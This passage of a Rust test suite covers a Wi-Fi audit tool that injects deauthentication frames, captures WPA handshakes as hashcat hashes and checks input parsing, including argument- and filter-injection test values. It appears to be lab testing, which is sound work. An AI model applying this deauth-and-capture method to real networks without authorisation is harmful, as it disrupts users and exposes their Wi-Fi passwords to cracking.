    /// ignored tests below and by the 2026-11-29 hardware session.
    fn stub_tools(tag: &str) -> (Tools, PathBuf) {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("uwifi-stub-{tag}-{}", std::process::id()));
        let fw = dir.join("firmware");
        fs::create_dir_all(&fw).unwrap();
        let script = dir.join("uwifi");
        fs::write(
            &script,
            b"#!/bin/bash\nprev=\"\"\nfor a in \"$@\"; do\n  if [ \"$prev\" = \"-w\" ]; then printf '%s\\n' \"$@\" > \"$a.argv\"; : > \"$a\"; fi\n  prev=\"$a\"\ndone\necho stub ok\n",
        )
        .unwrap();
        fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
        (Tools { uwifi: script, fw: fw.clone() }, dir)
    }

    fn argv_for(w: &Path) -> Vec<String> {
        fs::read_to_string(format!("{}.argv", w.display()))
            .unwrap_or_default()
            .lines()
            .map(|s| s.to_string())
            .collect()
    }

    #[test]
    fn capture_puts_globals_before_the_subcommand() {
        let (t, dir) = stub_tools("cap");
        let out = dir.join("scan.pcap");
        capture(&t, Some(1), 5, "PL", &out).expect("stub capture should succeed");
        let a = argv_for(&out);
        // uwifi parses global options BEFORE the verb; the reverse silently ignores them
        assert_eq!(a[0], "-F", "{a:?}");
        assert_eq!(a[1], t.fw.display().to_string(), "firmware must be passed explicitly");
        let verb = a.iter().position(|x| x == "capture").expect("subcommand present");
        assert!(
            a[..verb].iter().any(|x| x == "-C") && a[..verb].iter().any(|x| x == "-c"),
            "globals ended up after the verb: {a:?}"
        );
        assert!(a.contains(&"2412".to_string()) || a.contains(&"1".to_string()), "channel carried: {a:?}");
        assert!(a.contains(&"-T".to_string()) && a.contains(&"5".to_string()));
        assert!(out.is_file(), "capture reports success only if the pcap exists");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn survey_without_a_locked_channel_hops_bands() {
        let (t, dir) = stub_tools("hop");
        let out = dir.join("scan.pcap");
        capture(&t, None, 5, "PL", &out).unwrap();
        let a = argv_for(&out);
        assert!(a.contains(&"-b".to_string()) && a.contains(&"2,5".to_string()), "{a:?}");
        assert!(!a.iter().any(|s| s == "-c"), "no channel lock when hopping: {a:?}");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn an_empty_result_names_the_actual_failure_mode() {
        let t = "aa:aa:aa:aa:aa:aa".to_string();
        let c = "bb:bb:bb:bb:bb:bb".to_string();
        // still associated => the frames did nothing: a genuine finding about the AP
        assert_eq!(classify_empty(&t, &c, &[(c.clone(), t.clone())], true), EmptyReason::StillAssociated);
        // moved to a BSS we CAN hear => the handshake exists, the scope filter dropped it
        assert_eq!(
            classify_empty(&t, &c, &[(c.clone(), "cc:cc:cc:cc:cc:cc".to_string())], true),
            EmptyReason::Roamed("cc:cc:cc:cc:cc:cc".to_string())
        );
        // client gone from everywhere heard, target still there => reauth happened out of earshot
        assert_eq!(
            classify_empty(&t, &c, &[("dd:dd:dd:dd:dd:dd".to_string(), t.clone())], true),
            EmptyReason::ClientUnheard
        );
        // the target itself vanished => channel moved
        assert_eq!(classify_empty(&t, &c, &[], false), EmptyReason::TargetGone);
        // the four messages must be distinct; one generic string is what made this a lost afternoon
        let reasons = vec![
            EmptyReason::StillAssociated,
            EmptyReason::Roamed("cc:cc:cc:cc:cc:cc".into()),
            EmptyReason::ClientUnheard,
            EmptyReason::TargetGone,
        ];
        let good_rx = RadioStats { frames: 1000, bad_fcs: 10, legacy: 500, ht: 400, vht: 100, he: 0, dropped: 0 };
        let msgs: Vec<String> = reasons.iter().map(|r| explain_empty(r, &t, &c, &good_rx)).collect();
        let uniq: std::collections::HashSet<&String> = msgs.iter().collect();
        assert_eq!(uniq.len(), 4, "explanations collapsed into one: {msgs:?}");
        assert!(msgs[1].contains("cc:cc:cc:cc:cc:cc"), "must name the BSS to re-aim at");
        assert!(msgs[0].contains("stayed associated"), "{msg}", msg = msgs[0]);
        // the message must not claim a cause this run cannot see
        assert!(msgs[0].contains("cannot separate them"), "{}", msgs[0]);

        // "client not seen" means different things depending on what the receiver can hear. This card
        // tops out at VHT80 and the client it was tested against talks 802.11ax at 160 MHz, so most
        // of its unicast is not demodulable here at all; absence is weak evidence and the message must
        // say so instead of reporting a roam that may not have happened.
        let blind = RadioStats { frames: 900, bad_fcs: 120, legacy: 900, ht: 0, vht: 0, he: 0, dropped: 120 };
        let weak = explain_empty(&EmptyReason::ClientUnheard, &t, &c, &blind);
        assert!(weak.contains("weak evidence"), "{weak}");
        assert!(weak.contains("inconclusive"), "{weak}");
        let strong = explain_empty(&EmptyReason::ClientUnheard, &t, &c, &good_rx);
        assert!(strong.contains("did not cover"), "{strong}");
        assert!(!strong.contains("weak evidence"), "a good capture should not be hedged: {strong}");
    }

    /// Minimal beacon: 24-byte header, 12 fixed bytes, then whatever IEs the test needs.
    fn beacon(bssid: [u8; 6], ies: &[u8]) -> Vec<u8> {
        let mut f = Vec::new();
        f.extend_from_slice(&0x0080u16.to_le_bytes()); // mgmt, subtype 8
        f.extend_from_slice(&0u16.to_le_bytes());
        f.extend_from_slice(&[0xff; 6]);
        f.extend_from_slice(&bssid);
        f.extend_from_slice(&bssid);
        f.extend_from_slice(&0u16.to_le_bytes());
        f.extend_from_slice(&[0u8; 8]); // timestamp
        f.extend_from_slice(&100u16.to_le_bytes()); // interval
        f.extend_from_slice(&0u16.to_le_bytes()); // capabilities
        f.extend_from_slice(ies);
        f
    }

    #[test]
    fn a_beacon_states_its_own_channel() {
        let b = [0x02, 0x00, 0x5e, 0x10, 0x00, 0xa1];
        // DS Parameter Set (tag 3) on 2.4 GHz
        assert_eq!(frame_channel(&beacon(b, &[3, 1, 1])), Some(1));
        assert_eq!(frame_channel(&beacon(b, &[3, 1, 11])), Some(11));
        // HT Operation (tag 61) carries the primary channel; this is what 5 GHz beacons use
        assert_eq!(frame_channel(&beacon(b, &[61, 3, 36, 0, 0])), Some(36));
        // an unrelated IE first must not stop the walk
        assert_eq!(frame_channel(&beacon(b, &[0, 5, b'h', b'e', b'l', b'l', b'o', 3, 1, 6])), Some(6));
        assert_eq!(frame_bssid(&beacon(b, &[3, 1, 1])).as_deref(), Some("02:00:5e:10:00:a1"));
    }

    #[test]
    fn malformed_frames_yield_no_channel_rather_than_a_guess() {
        let b = [0xaa; 6];
        // not a beacon or probe response
        assert_eq!(frame_channel(&deauth_frame(b, b, 0)), None);
        // too short to contain the fixed fields
        assert_eq!(frame_channel(&beacon(b, &[3, 1, 1])[..36]), None);
        // a zero-length IE must terminate the walk, not spin
        assert_eq!(frame_channel(&beacon(b, &[0, 0, 3, 1, 6])), None);
        // a length that runs past the end of the frame
        assert_eq!(frame_channel(&beacon(b, &[3, 200, 6])), None);
        // a channel number that is not a channel
        assert_eq!(frame_channel(&beacon(b, &[3, 1, 200])), None);
        // radiotap stripping refuses nonsense instead of slicing out of bounds
        assert_eq!(strip_radiotap(&[0, 0, 255, 255, 1, 2, 3]), None);
        assert_eq!(strip_radiotap(&[1, 0, 8, 0, 0, 0, 0, 0, 9]), None);
        assert_eq!(strip_radiotap(&[0, 0, 8, 0, 0, 0, 0, 0, 9]), Some(&[9u8][..]));
    }

    #[test]
    fn advertised_channels_override_the_tuned_estimate() {
        // two BSSs, each beaconning a different channel than the estimate we are correcting
        let a = [0x02, 0x00, 0x5e, 0x10, 0x00, 0xa3];
        let b = [0x02, 0x00, 0x5e, 0x10, 0x00, 0xa4];
        let frames = vec![
            beacon(a, &[3, 1, 7]),
            beacon(a, &[3, 1, 7]),
            beacon(a, &[3, 1, 5]), // one stray hearing, must lose the vote
            beacon(b, &[3, 1, 11]),
        ];
        let dir = std::env::temp_dir().join(format!("advchan-{}", std::process::id()));
        fs::create_dir_all(&dir).unwrap();
        let pcap = dir.join("x.pcap");
        fs::write(&pcap, write_pcap(&frames)).unwrap();
        let adv = advertised_channels(&pcap);
        assert_eq!(adv.get("02:00:5e:10:00:a3").and_then(|m| m.get(&7)), Some(&2));
        let mut aps = vec![
            Ap { bssid: "02:00:5e:10:00:a3".into(), channel: 5, privacy: "WPA2".into(), cipher: String::new(), akm: "PSK".into(), raw_akm: "1027074".into(), signal: Some(-40), essid: "x".into() },
            Ap { bssid: "02:00:5e:10:00:a4".into(), channel: 0, privacy: String::new(), cipher: String::new(), akm: String::new(), raw_akm: String::new(), signal: None, essid: "y".into() },
        ];
        let corrected = apply_advertised_channels(&mut aps, &pcap);
        assert_eq!(corrected, 2, "both rows changed");
        assert_eq!(aps[0].channel, 7, "the advertised primary channel wins over the tuned estimate");
        assert_eq!(aps[1].channel, 11, "a missing estimate is filled in");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn inject_uses_a_low_legacy_rate_so_the_ap_can_decode_it() {
        let (t, dir) = stub_tools("rate");
        let frames = dir.join("d.pcap");
        fs::write(&frames, write_pcap(&[deauth_frame([1; 6], [2; 6], 0)])).unwrap();
        let out = dir.join("o.pcap");
        inject_record(&t, 1, "PL", &frames, 1, 300, &out).unwrap();
        let a = argv_for(&out);
        let i = a.iter().position(|x| x == "-R").unwrap_or_else(|| panic!("no rate set: {a:?}"));
        assert_eq!(a[i + 1], DEFAULT_TX_RATE, "{a:?}");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn an_unusable_tx_rate_falls_back_instead_of_reaching_the_radio() {
        assert_eq!(tx_rate_from(None), "6");
        assert_eq!(tx_rate_from(Some("")), "6");
        assert_eq!(tx_rate_from(Some("24")), "24");
        assert_eq!(tx_rate_from(Some("5.5")), "5.5");
        assert_eq!(tx_rate_from(Some("-R evil")), "6", "must not smuggle an argument");
        assert_eq!(tx_rate_from(Some("0")), "6");
        assert_eq!(tx_rate_from(Some("108")), "6", "beyond legacy rates");
        assert_eq!(tx_rate_from(Some("mcs7")), "6", "HT MCS not accepted here");
    }

    #[test]
    fn an_ap_address_is_not_offered_as_a_client() {
        // observed live: mesh backhaul frames carry another node's MAC as the source, so it lands in
        // the station list. Deauthing that address would target infrastructure, not a station.
        let a = "02:00:5e:10:00:a5";
        let b = "02:00:5e:10:00:a6";
        let c = "02:00:5e:10:00:a7";
        let beacon = |x: &str| format!("0x0008\t{x}\t{x}\t4c414231\t1027074\t0x008c\t5500\t-60");
        let bridged = format!("0x0024\t{a}\t{b}\t\t\t\t5500\t-60");
        let real = format!("0x0024\t{a}\t{c}\t\t\t\t5500\t-61");
        let rows = parse_rows(&format!("{}\n{}\n{}\n{}\n", beacon(a), beacon(b), bridged, real));
        let (aps, stas) = survey_from_rows(&rows);
        assert_eq!(aps.len(), 2);
        assert!(
            stas.iter().any(|(m, bssid)| m == c && bssid == a),
            "the real station must stay: {stas:?}"
        );
        assert!(!stas.iter().any(|(m, _)| m == b), "a BSSID must not be offered as a client: {stas:?}");
    }

    #[test]
    fn join_traffic_is_scoped_to_the_target_bss_and_never_interpolates_garbage() {
        let f = join_traffic_filter(Some("02:00:5E:10:00:A3"));
        assert!(f.ends_with("&& wlan.bssid==02:00:5e:10:00:a3"), "{f}");
        assert!(f.starts_with('('), "the base filter must stay parenthesised: {f}");
        // anything that is not a MAC falls back to the unscoped filter rather than reaching tshark
        assert_eq!(join_traffic_filter(None), JOIN_TRAFFIC_FILTER);
        assert_eq!(join_traffic_filter(Some("not a mac")), JOIN_TRAFFIC_FILTER);
        assert_eq!(
            join_traffic_filter(Some("02:00:5e:10:00:a3 && 1==1")),
            JOIN_TRAFFIC_FILTER,
            "a filter-injection attempt must not be concatenated"
        );
    }

    #[test]
    fn radio_summary_is_parsed_from_the_real_uwifi_table() {
        // verbatim from a locked 2.4 GHz capture on this card
        let one = "channel        freq       frames  bad FCS   legacy       HT      VHT      HE      bytes\n\
                   1              2412         1396       23     1362       34       0        0     114828\n\
                   total: 1396 frames, 23 bad FCS in 6.0s\n";
        let st = parse_uwifi_summary(one);
        assert_eq!(
            st,
            RadioStats { frames: 1396, bad_fcs: 23, legacy: 1362, ht: 34, vht: 0, he: 0, dropped: 0 }
        );
        assert!(st.decoded_high_rate());
        assert!((st.bad_fcs_percent() - 1.6).abs() < 0.1);
        assert!(!st.summary_line().contains("not the network"), "a good capture must not be hedged");

        // verbatim from a two-band hop: every channel zero except a few, nothing above legacy
        let hop = "173            5865            0        0        0        0        0        0          0\n\
                   177            5885            0        0        0        0        0        0          0\n\
                   total: 150 frames, 44 bad FCS in 12.0s\n";
        let h = parse_uwifi_summary(hop);
        assert_eq!((h.frames, h.bad_fcs), (150, 44));
        assert!(!h.decoded_high_rate(), "no HT/VHT/HE decoded");
        assert!((h.bad_fcs_percent() - 29.3).abs() < 0.2);
        let line = h.summary_line();
        assert!(line.contains("describes this reception"), "{line}");
        assert!(line.contains("not the network"), "{line}");

        // junk and headers must not produce numbers
        let junk = parse_uwifi_summary("Injecting on 1\nsent 4 frames in 1.7s\n");
        assert_eq!(junk, RadioStats::default());
        assert!(!junk.summary_line().contains("not the network"), "zero frames says nothing");
    }

    #[test]
    fn the_requested_window_is_not_silently_doubled() {
        assert_eq!(survey_window(480, true), 30, "an action gets the operator's window, not the survey");
        assert_eq!(survey_window(480, false), 480, "a bare survey listens for as long as asked");
        assert_eq!(survey_window(10, true), 10, "never lengthen a short request");
        assert_eq!(survey_window(0, true), 0);
    }

    #[test]
    fn an_empty_harvest_explains_itself_instead_of_shrugging() {
        // tshark columns are: type_subtype <TAB> eapol.type
        let idle = parse_join_counts("0x0008\t\n0x0008\t\n");
        assert_eq!(idle, JoinTraffic { eapol: 0, auth: 0, reassoc: 0 });
        assert!(explain_join_traffic(&idle, &FtEvidence::default()).contains("no join activity"));

        // clients reassociate and no EAPOL exists to capture - which now has three distinct answers
        // depending on what the join frames themselves carry
        let ft = parse_join_counts("0x0002\t\n0x0002\t\n0x000b\t\n");
        assert_eq!(ft, JoinTraffic { eapol: 0, auth: 1, reassoc: 2 });

        let seen = FtEvidence { assoc: 1, reassoc: 2, readable: 3, ..Default::default() };
        let missed = explain_join_traffic(&ft, &seen);
        assert!(missed.contains("802.11r is not the reason"), "{missed}");
        assert!(missed.contains("lock one channel"), "{missed}");

        let fast = FtEvidence {
            assoc: 1, reassoc: 2, readable: 3, ft_frames: 3,
            ftie: 3, mdid: 3, rsnxe: 1, pmkids: 2,
        };
        let yes = explain_join_traffic(&ft, &fast);
        assert!(yes.contains("fast-transition element"), "{yes}");
        assert!(yes.contains("will not yield a 22000"), "must state the consequence: {yes}");
        assert!(yes.contains("2 PMKID(s) were already offered"), "must use the evidence: {yes}");

        // The definitive sentence is reserved for a full sample; a partial one is the mixed message.
        let half = FtEvidence { assoc: 1, reassoc: 2, readable: 3, ft_frames: 1, ftie: 1, ..Default::default() };
        let some = explain_join_traffic(&ft, &half);
        assert!(some.contains("this BSS is mixed"), "{some}");
        assert!(some.contains("are capturable"), "the actionable half must stay open: {some}");
        assert!(!some.contains("will not yield a 22000"), "must not over-claim: {some}");

        let fast_no_pmkid = FtEvidence {
            assoc: 1, reassoc: 2, readable: 3, ft_frames: 3, ftie: 3, ..Default::default()
        };
        assert!(
            explain_join_traffic(&ft, &fast_no_pmkid).contains("no PMKID was offered"),
            "the PMKID option must be qualified by what was seen"
        );

        // Joins seen but too few readable to attribute: neither verdict is available yet.
        let thin = FtEvidence { assoc: 0, reassoc: 1, readable: 1, ft_frames: 1, ftie: 1, ..Default::default() };
        let thin_msg = explain_join_traffic(&ft, &thin);
        assert!(thin_msg.contains("too thin a sample"), "{thin_msg}");
        assert!(!thin_msg.contains("will not yield a 22000"), "{thin_msg}");

        // One readable join with no FTIE must NOT produce the definitive absence verdict: the sample
        // gate has to be symmetric, or a single forged or single surviving frame decides it.
        let one = FtEvidence { assoc: 1, reassoc: 0, readable: 1, ..Default::default() };
        let thin_absent = explain_join_traffic(
            &JoinTraffic { eapol: 0, auth: 0, reassoc: 1 }, &one);
        assert!(thin_absent.contains("too thin a sample"), "{thin_absent}");
        assert!(
            !thin_absent.contains("802.11r is not the reason"),
            "a one-frame sample cannot carry that sentence: {thin_absent}"
        );
        // Two readable joins, neither with FT, is the smallest sample the verdict is allowed for.
        let two = FtEvidence { assoc: 2, reassoc: 0, readable: 2, ..Default::default() };
        assert!(explain_join_traffic(
            &JoinTraffic { eapol: 0, auth: 0, reassoc: 2 }, &two
        )
        .contains("802.11r is not the reason"));

        // join counts with no readable request: honest about not knowing
        let blind = explain_join_traffic(&ft, &FtEvidence::default());
        assert!(blind.contains("cannot say"), "{blind}");

        // a genuine 4-way in progress but never completed
        let partial = parse_join_counts("\t3\n\t3\n\t1\n");
        assert_eq!(partial.eapol, 3);
        assert!(explain_join_traffic(&partial, &FtEvidence::default()).contains("incomplete"));

        // joins AND handshakes, just not for the pinned target
        let mixed = parse_join_counts("0x000b\t\n\t3\n\t3\n\t3\n\t3\n");
        assert_eq!(mixed, JoinTraffic { eapol: 4, auth: 1, reassoc: 0 });
        assert!(explain_join_traffic(&mixed, &FtEvidence::default()).contains("none completed for the pinned target"));
    }

    #[test]
    fn a_quiet_channel_is_not_reported_as_a_broken_radio() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("uwifi-quiet-{}", std::process::id()));
        fs::create_dir_all(dir.join("firmware")).unwrap();
        let mk = |body: &str| {
            let s = dir.join("uwifi");
            fs::write(&s, format!("#!/bin/bash\n{body}\nexit 0\n")).unwrap();
            fs::set_permissions(&s, fs::Permissions::from_mode(0o755)).unwrap();
            Tools { uwifi: s, fw: dir.join("firmware") }
        };
        let out = dir.join("q.pcap");
        // opens fine, hears nothing, writes no pcap (uwifi creates it lazily)
        let e = capture(&mk("echo Opening adapter 0 and loading firmware..."), Some(9), 2, "PL", &out)
            .expect_err("no file must be an error");
        assert!(e.contains("no frames were heard"), "{e}");
        assert!(e.contains("rather than a fault or a blocked country code"), "{e}");
        // a real device failure must NOT be described as an empty channel
        let e2 = capture(
            &mk("echo 'could not open adapter 0: could not claim interface 0: Access denied' 1>&2"),
            Some(9), 2, "PL", &out,
        )
        .expect_err("device failure must surface");
        assert!(e2.contains("adapter unavailable"), "{e2}");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn an_invalid_country_is_never_forwarded_as_an_argument() {
        let (t, dir) = stub_tools("cc");
        let out = dir.join("scan.pcap");
        capture(&t, Some(1), 3, "-x evil", &out).unwrap();
        let a = argv_for(&out);
        assert!(!a.iter().any(|s| s == "-C"), "{a:?}");
        assert!(!a.iter().any(|s| s.contains("evil")), "{a:?}");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn inject_replays_the_frame_file_and_records_rx_in_the_same_run() {
        let (t, dir) = stub_tools("inj");
        let frames = dir.join("deauth.pcap");
        fs::write(&frames, write_pcap(&[deauth_frame(
            [0x02, 0x00, 0x5e, 0x10, 0x00, 0xa2],
            [0x02, 0x00, 0x5e, 0x10, 0x00, 0xa1],
            0,
        )])).unwrap();
        let out = dir.join("inj-rx.pcap");
        inject_record(&t, 1, "PL", &frames, 1, 300, &out).unwrap();
        let a = argv_for(&out);
        let verb = a.iter().position(|x| x == "inject").expect("subcommand present");
        assert!(a[..verb].iter().any(|x| x == "-c"), "inject needs a channel: {a:?}");
        assert!(a.contains(&"-r".to_string()) && a.contains(&"-w".to_string()), "{a:?}");
        // -n 0 stops at the end of the replay file; a positive count here means "send forever"
        let n = a.iter().position(|x| x == "-n").expect("-n present");
        assert_eq!(a[n + 1], "0", "{a:?}");
        assert!(out.is_file(), "the record-while-transmitting pcap is what removes the blind spot");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_run_that_produces_no_capture_is_an_error_not_an_empty_success() {
        // the whole reason native_handshake can trust its input: silence from uwifi must not read as
        // "captured nothing, but fine"
        let dir = std::env::temp_dir().join(format!("uwifi-null-{}", std::process::id()));
        fs::create_dir_all(dir.join("firmware")).unwrap();
        let script = dir.join("uwifi");
        fs::write(&script, "#!/bin/bash\nexit 0\n").unwrap();
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
        let t = Tools { uwifi: script, fw: dir.join("firmware") };
        let out = dir.join("missing.pcap");
        let e = capture(&t, Some(1), 2, "PL", &out).expect_err("no file means failure");
        assert!(!e.is_empty());
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    #[ignore = "needs the real uwifi build and the card to be reported (not necessarily free)"]
    fn the_real_helper_accepts_our_argv_and_fails_at_the_device_not_at_our_flags() {
        // This is the strongest statement available while another driver owns the card. It runs the
        // EXACT argv the wrapper would send through the REAL uwifi binary: if my option set or order
        // were wrong, uwifi prints a usage/unrecognized-option error and exits before touching USB.
        // Reaching the claim/open stage therefore proves the wrapper talks to the tool correctly -
        // it only leaves the device outcome unproven, which is the part that needs the card free.
        let t = discover().expect("uwifi not built - run the Kismet userspace-wifi make");
        let pcap = std::env::temp_dir().join(format!("wa-argv-{}.pcap", std::process::id()));
        let _ = fs::remove_file(&pcap);
        let tail: Vec<String> = vec![
            "capture".into(), "-T".into(), "2".into(), "-w".into(), pcap.display().to_string(),
        ];
        let (o, e, ok) = capped(&t.uwifi, &uwifi_args(&t, &tail, Some(1), "PL"), Duration::from_secs(60));
        let all = format!("{o}{e}");
        fs::remove_file(&pcap).ok();
        for bad in ["usage:", "unrecognized", "invalid option", "Unknown option"] {
            assert!(!all.to_ascii_lowercase().contains(bad), "our argv was rejected ({bad}):\n{all}");
        }
        if ok {
            // card was free and the capture worked: that is the live path, fully verified
            println!("live capture succeeded - the wrapper's radio path is verified end to end");
            return;
        }
        assert!(
            all.contains("claim") || all.contains("could not open") || all.contains("Access denied")
                || all.contains("No such device"),
            "uwifi failed for a reason we do not understand:\n{all}"
        );
    }

    /// A uwifi stand-in that replays the captures recorded from the real card on 2026-11-29:
    /// `capture` yields the busy-channel pcap, `inject` yields the pcap that actually contained the
    /// rejoin handshake. Everything downstream - tshark, hcxpcapngtool, scoping, file permissions,
    /// the JSON the GUI parses - is the real thing.
    fn replay_tools(tag: &str) -> (Tools, PathBuf) {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("uwifi-replay-{tag}-{}", std::process::id()));
        let fw = dir.join("firmware");
        fs::create_dir_all(&fw).unwrap();
        let script = dir.join("uwifi");
        fs::write(
            &script,
            r#"#!/bin/bash
if [[ " $* " == *" list "* ]]; then
  printf 'index interface    driver     usb id     usb path     speed\n'
  printf '0     mt76x2-0     mt76x2u    0e8d:7612  0-2          5Gbps\n'
  exit 0
fi
prev=""
for a in "$@"; do
  if [ "$prev" = "-w" ]; then
    case " $* " in
      *" inject "*) cp /tmp/uwifi-cap/inj.pcap "$a" ;;
      *)            cp /tmp/uwifi-cap/join.pcap "$a" ;;
    esac
  fi
  prev="$a"
done
echo "sent 4 frames in 1.7s, 4 status reports, 0 acked; received 4902 frames"
exit 0
"#,
        )
        .unwrap();
        fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
        (Tools { uwifi: script, fw: fw.clone() }, dir)
    }

    fn private_dir(p: PathBuf) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        fs::create_dir_all(&p).unwrap();
        fs::set_permissions(&p, fs::Permissions::from_mode(0o700)).unwrap();
        p
    }

    #[test]
    #[ignore = "needs the captures recorded from the MT7612U on 2026-11-29"]
    fn advertised_channels_are_read_from_real_radiotap() {
        // Guards against the correction being silently inert: uwifi writes linktype 127, so if the
        // radiotap strip or the IE walk were wrong this would return an empty map and every channel
        // would quietly keep its tuned estimate - which looks identical to "the beacons agreed".
        let adv = advertised_channels(&recorded("join.pcap"));
        assert!(!adv.is_empty(), "no advertised channels parsed from a real capture");
        assert_eq!(
            adv.get("02:00:5e:10:00:a1").and_then(|m| m.iter().max_by_key(|(_, n)| **n).map(|(c, _)| *c)),
            Some(1),
            "that BSS was beaconning ch1 in this capture: {adv:?}"
        );
    }

    #[test]
    #[ignore = "replays the captures recorded from the MT7612U on 2026-11-29"]
    fn preflight_allows_the_real_target_and_blocks_one_that_is_not_there() {
        let (t, dir) = replay_tools("pre");
        let work = private_dir(dir.join("w"));
        // join.pcap really contains the Sagemcom target on ch1, so the lock is confirmed
        preflight_channel(&t, 1, "02:00:5e:10:00:a1", "PL", &work).expect("target must be confirmed");
        // a BSSID absent from that channel must stop the run BEFORE any frame is sent
        let e = preflight_channel(&t, 1, "de:ad:be:ef:00:01", "PL", &work)
            .expect_err("an unheard target must not be transmitted at");
        assert!(e.contains("was not heard on channel 1"), "{e}");
        assert!(e.contains("nothing was transmitted"), "{e}");
        // chan 0 is never a valid transmit lock
        assert!(preflight_channel(&t, 0, "02:00:5e:10:00:a1", "PL", &work).is_err());
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    #[ignore = "replays the captures recorded from the MT7612U on 2026-11-29"]
    fn run_with_finishes_a_native_handshake_job_end_to_end() {
        // WHY THIS LOOKED FLAKY, now explained: it drives the real helper, so it needs the card. The
        // MT7612U has one owner at a time, and the hardware tests run in parallel with each other by
        // default - one test's uwifi capture makes another's `preflight` come up empty and the job ends
        // with exit 1. Observed directly on 2026-11-30 while this suite ran: a leftover
        // `uwifi ... -c 1 capture -T 2` was named as the holder by the contention check, and
        // `--test-threads=1` takes the whole suite from two failures to 90/90. Run the hardware tests
        // serially; a parallel failure here says nothing about the code.
        recorded("join.pcap");
        recorded("inj.pcap");
        let (t, dir) = replay_tools("e2e");
        let out = private_dir(dir.join("captures"));
        let cfg = Cfg {
            bssid: "02:00:5e:10:00:a1".to_string(),
            chan: 1,
            secs: 2,
            auto: "2".to_string(),
            country: "PL".to_string(),
            out: out.clone(),
            ..Default::default()
        };
        // the operator's pick, piped exactly as the GUI pipes it
        let code = run_with(
            &t,
            &cfg,
            || "02:00:5e:10:00:a2".to_string(),
        );
        assert_eq!(code, 0, "the job did not complete");
        let hashes: Vec<PathBuf> = fs::read_dir(&out)
            .map(|rd| rd.filter_map(|e| e.ok()).map(|e| e.path()).filter(|p| p.extension().map(|x| x == "22000").unwrap_or(false)).collect())
            .unwrap_or_default();
        assert_eq!(hashes.len(), 1, "expected exactly one hash file, found {hashes:?}");
        let meta = fs::metadata(&hashes[0]).unwrap();
        assert_eq!(meta.permissions().mode() & 0o777, 0o600, "a capture file must be owner-only");
        let body = fs::read_to_string(&hashes[0]).unwrap();
        assert!(body.starts_with("WPA*02*"), "expected a handshake hash, got {body}");
        assert_eq!(scope_22000(&body, "02:00:5e:10:00:a1").len(), 1);
        assert!(scope_22000(&body, "de:ad:be:ef:00:01").is_empty(), "must not carry other BSSIDs");
        // the temp work dir must not survive the run
        assert_eq!(fs::read_dir(&out).map(|rd| rd.count()).unwrap_or(0), 1, "work dir left behind");
        fs::remove_dir_all(&dir).ok();
    }

    #[test]
    #[ignore = "replays the captures recorded from the MT7612U on 2026-11-29"]
    fn json_output_still_matches_what_the_gui_parses() {
        // The GUI hand-parses bssid/essid/channel/signal/clients_macs off wifi-audit's stdout; this
        // pins that contract against REAL decoded frames, because a renamed key or a MAC that stops
        // being normalized shows up here rather than as an empty target list.
        let (rows, aps, stas) = survey_from_pcap(&recorded("live.pcap")).unwrap();
        assert!(!rows.is_empty());
        let json = aps_to_json(&aps, &stas);
        assert!(json.starts_with("{\"aps\":["), "{json}");
        assert!(json.contains("\"bssid\":\"02:00:5e:10:00:a1\""));
        assert!(json.contains("\"essid\":\"LAB_WIFI_ROUTER_2.4\""));
        assert!(json.contains("\"raw_akm\":\"1027074\""));
        // a busy channel lists many stations, so assert membership rather than an exact array
        assert!(
            json.contains("\"02:00:5e:10:00:a2\""),
            "the picked client must appear in clients_macs: {json}"
        );
        // count and list must never disagree
        for a in &aps {
            let n = stas.iter().filter(|(_, b)| *b == a.bssid).count();
            assert!(json.contains(&format!("\"clients\":{n},")), "count mismatch for {}", a.bssid);
        }
    }

    // ---- integration, against frames recorded from THIS card on 2026-11-29.
    // Ignored by default because /tmp does not survive forever. Run them explicitly with:
    //   cargo test --release -- --ignored native::
    // They PANIC when the captures are gone rather than passing vacuously - a hardware test that
    // silently skips is worse than one that was never written.

    const REAL_TARGET: &str = "02:00:5e:10:00:a1";
    const REAL_SSID: &str = "LAB_WIFI_ROUTER_2.4";

    fn recorded(name: &str) -> PathBuf {
        let p = PathBuf::from("/tmp/uwifi-cap").join(name);
        assert!(
            p.is_file(),
            "missing {} - re-record it with uwifi capture, or delete this test; do not let it pass \
             by absence",
            p.display()
        );
        p
    }

    #[test]
    #[ignore = "needs the captures recorded from the MT7612U on 2026-11-29"]
    fn decodes_real_frames_recorded_from_this_card() {
        // This is the field-name check the unit tests cannot make: it runs the production decode
        // path over genuine radiotap from uwifi, so a renamed tshark field or a wrong nibble mask
        // fails HERE instead of showing the operator an empty survey.
        let (rows, aps, stas) = survey_from_pcap(&recorded("live.pcap")).unwrap();
        assert!(rows.len() > 500, "expected a busy channel, got {}", rows.len());
        let ap = aps
            .iter()
            .find(|a| a.bssid == REAL_TARGET)
            .unwrap_or_else(|| panic!("target BSS absent from its own capture; saw {} APs", aps.len()));
        assert_eq!(ap.essid, REAL_SSID, "SSID must survive hex decoding intact");
        assert_eq!(ap.channel, 1);
        assert_eq!(ap.akm, "PSK", "1027074 is 00-0f-ac:2");
        assert_eq!(ap.privacy, "WPA2");
        let sig = ap.signal.expect("radiotap carries a signal value");
        assert!((-95..0).contains(&sig), "implausible signal {sig}");
        // and the station we deauthed must show up as associated to THIS bss
        assert!(
            stas.iter().any(|(_, b)| b == REAL_TARGET),
            "no station resolved onto the target BSS"
        );
        // every reported BSSID must be MAC-shaped: a shifted column would put an ESSID here
        assert!(aps.iter().all(|a| normalize_mac(&a.bssid).is_some()));
    }

    #[test]
    #[ignore = "needs the inject+capture pair recorded from the MT7612U on 2026-11-29"]
